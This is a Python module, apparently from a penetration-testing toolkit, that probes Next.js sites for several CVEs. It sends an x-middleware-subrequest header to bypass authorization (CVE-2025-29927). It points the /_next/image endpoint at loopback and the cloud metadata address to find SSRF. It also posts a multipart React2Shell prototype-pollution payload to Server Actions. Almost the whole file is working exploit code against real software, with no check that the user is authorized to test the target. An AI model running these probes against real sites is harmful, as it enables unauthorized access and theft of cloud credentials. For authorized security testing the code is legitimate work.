#!/usr/bin/env python3
"""nextjs_rce.py - Next.js attack-surface probes.

Depth:
  * React2Shell (CVE-2025-55182 / CVE-2025-66478) version + canary probe
  * middleware authorization bypass (CVE-2025-29927) via x-middleware-subrequest
  * /_next/image optimizer SSRF to loopback/metadata
  * Server Action / RSC reachability surface detection
  * build/action/version fingerprinting
"""
import re
import uuid
from urllib.parse import quote, urljoin

import requests

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()
FINDINGS = []
_SEEN = set()

VULN_NEXT_PREFIXES = ("15.0.", "15.1.", "15.2.", "15.3.", "15.4.", "15.5.",
                      "16.0.")
MIDDLEWARE_HEADERS = (
    "middleware:middleware:middleware:middleware:middleware",
    "src/middleware:src/middleware:src/middleware:src/middleware:src/middleware",
    "pages/middleware:pages/middleware:pages/middleware:pages/middleware:pages/middleware",
    "middleware:middleware:middleware:middleware:middleware:middleware",
)
PROTECTED_PATHS = (
    "/admin", "/dashboard", "/account", "/settings",
    "/api/admin", "/api/users", "/api/me", "/api/private", "/api/internal",
)
IMAGE_TARGETS = (
    "http://127.0.0.1:80/",
    "http://localhost:80/",
    "http://169.254.169.254/latest/meta-data/",
)
IMAGE_MARKERS = ("ami-id", "instance-id", "security-credentials",
                 "root:x:", "127.0.0.1", "localhost")
LOGIN_MARKERS = ("sign in", "sign-in", "login", "unauthorized", "forbidden",
                 "access denied", "authentication required")


def finding(severity, title, url, detail="", evidence=""):
    key = (title, url)
    if key in _SEEN:
        return
    _SEEN.add(key)
    f = {"module": "nextjs_rce", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:180]}")


def _session():
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    return s


def _looks_login(response):
    text = (response.text or "").lower()
    return any(marker in text for marker in LOGIN_MARKERS)


def _action_ids(text):
    ids = set(re.findall(r"\b([0-9a-f]{40})\b", text or ""))
    for match in re.finditer(
            r"(?:createServerReference|serverReference|actionId|Next-Action)"
            r"[^0-9a-f]{0,40}([0-9a-f]{40})", text or "", re.I):
        ids.add(match.group(1))
    return sorted(ids)


def detect_nextjs(base_url, session):
    info = {"is_next": False, "build_id": None, "action_ids": [],
            "scripts": []}
    try:
        response = session.get(base_url, verify=False, timeout=10)
    except Exception:
        return info
    body = response.text or ""
    if "/_next/static/" in body or "__NEXT_DATA__" in body:
        info["is_next"] = True
    match = re.search(r"/_next/static/([A-Za-z0-9_-]+)/_buildManifest\.js", body)
    if match:
        info["build_id"] = match.group(1)
    scripts = list(dict.fromkeys(re.findall(
        r"/_next/static/[A-Za-z0-9_./-]+\.js", body)))[:10]
    info["scripts"] = scripts
    action_ids = set(_action_ids(body))
    for script in scripts:
        try:
            js = session.get(urljoin(base_url.rstrip("/") + "/", script),
                             verify=False, timeout=8)
            action_ids.update(_action_ids(js.text))
        except Exception:
            pass
    info["action_ids"] = sorted(action_ids)[:10]
    return info


def version_hint(base_url, session):
    for path in ("/api/version", "/package.json"):
        try:
            response = session.get(base_url.rstrip("/") + path,
                                   verify=False, timeout=6)
            match = re.search(r'"next"\s*:\s*"([0-9.]+)"', response.text or "")
            if match:
                return match.group(1)
        except Exception:
            pass
    return ""


def middleware_bypass(base_url, session):
    """Probe CVE-2025-29927: x-middleware-subrequest auth bypass."""
    base = base_url.rstrip("/")
    for path in PROTECTED_PATHS:
        probe = f"{base}{path}?next_probe={uuid.uuid4().hex[:8]}"
        try:
            baseline = session.get(probe, verify=False, timeout=8,
                                   allow_redirects=False)
        except Exception:
            continue
        if baseline.status_code not in (401, 403, 407) and \
                not _looks_login(baseline):
            continue
        for value in MIDDLEWARE_HEADERS:
            try:
                bypass = session.get(
                    probe, headers={"x-middleware-subrequest": value},
                    verify=False, timeout=8, allow_redirects=False)
            except Exception:
                continue
            if bypass.status_code == 200 and not _looks_login(bypass):
                finding(
                    "HIGH",
                    "Next.js middleware authorization bypass (CVE-2025-29927)",
                    probe,
                    f"baseline={baseline.status_code} bypass={bypass.status_code}; "
                    f"header value starts {value[:24]}...",
                    bypass.text[:300])
                break


def image_optimizer_ssrf(base_url, session):
    """Probe /_next/image for loopback/metadata SSRF."""
    base = base_url.rstrip("/")
    for target in IMAGE_TARGETS:
        probe = (f"{base}/_next/image?url={quote(target, safe='')}"
                 f"&w=64&q=75")
        try:
            response = session.get(probe, verify=False, timeout=8,
                                   allow_redirects=False)
        except Exception:
            continue
        body = (response.text or "").lower()
        content_type = (response.headers.get("Content-Type") or "").lower()
        if response.status_code == 200 and (
                any(marker in body for marker in IMAGE_MARKERS)
                or (content_type.startswith("image/") and len(body) > 100)):
            finding(
                "HIGH",
                "Next.js image optimizer fetched an internal target",
                probe,
                f"target={target} status={response.status_code} "
                f"content-type={content_type or '-'}",
                response.text[:300])


def server_action_surface(base_url, info, session):
    """Detect reachable Server Actions/RSC surfaces without exploiting them."""
    base = base_url.rstrip("/")
    for action_id in info.get("action_ids", [])[:5]:
        try:
            response = session.post(
                base + "/", data="[]",
                headers={"Next-Action": action_id,
                         "Accept": "text/x-component",
                         "Content-Type": "text/plain"},
                verify=False, timeout=8, allow_redirects=False)
        except Exception:
            continue
        content_type = (response.headers.get("Content-Type") or "").lower()
        if response.status_code in (200, 201) and (
                "text/x-component" in content_type
                or "x-action" in " ".join(response.headers).lower()):
            finding("MEDIUM", "Next.js Server Action surface reachable",
                    base + "/",
                    f"action={action_id} status={response.status_code}",
                    response.text[:200])
            break


def rsc_surface(base_url, session):
    base = base_url.rstrip("/")
    try:
        response = session.get(
            base + "/?rsc_probe=" + uuid.uuid4().hex[:8],
            headers={"RSC": "1", "Accept": "text/x-component"},
            verify=False, timeout=8, allow_redirects=False)
    except Exception:
        return
    content_type = (response.headers.get("Content-Type") or "").lower()
    if response.status_code == 200 and "text/x-component" in content_type:
        finding("LOW", "Next.js RSC endpoint exposed", base + "/",
                "RSC response accepted", response.text[:200])


def react2shell_canary(base_url, action_id, session):
    marker = f"r2s-{uuid.uuid4().hex[:12]}"
    url = base_url.rstrip("/") + "/"
    files = {
        "0": (None, '["$K1"]'),
        "1": (None, '{"then":"$1:__proto__:then"}'),
        "2": (None, '{"status":"resolved_model","reason":0,"_response":'
                    '{"_prefix":"' + marker + '","_chunks":""}}'),
    }
    headers = {"Next-Action": action_id, "Accept": "text/x-component"}
    try:
        response = session.post(url, files=files, headers=headers,
                                verify=False, timeout=10)
        return marker in (response.text or "")
    except Exception:
        return False


def run(targets, auth_token=None, **_):
    FINDINGS.clear()
    _SEEN.clear()
    session = _session()
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"
    for base_url in targets:
        ok, reason = probe_reachable(session, base_url)
        if not ok:
            unreachable_report(__name__, base_url, reason)
            continue

        print(f"\033[1;35m[*] Next.js surface → {base_url}\033[0m")
        info = detect_nextjs(base_url, session)
        if not info["is_next"]:
            print("   [-] not Next.js — skip")
            continue
        version = version_hint(base_url, session)
        if version and version.startswith(VULN_NEXT_PREFIXES):
            finding("HIGH", f"Next.js {version} in vulnerable React2Shell range",
                    base_url, f"build_id={info['build_id']}",
                    "CVE-2025-66478: 15.0.0–15.5.6, 16.0.0–16.0.6")
        middleware_bypass(base_url, session)
        image_optimizer_ssrf(base_url, session)
        server_action_surface(base_url, info, session)
        rsc_surface(base_url, session)
        for action_id in info["action_ids"][:5]:
            if react2shell_canary(base_url, action_id, session):
                finding("CRITICAL", "React2Shell canary reflected",
                        base_url, f"Action ID: {action_id}",
                        "Multipart Server Action payload echoed the canary.")
    return FINDINGS
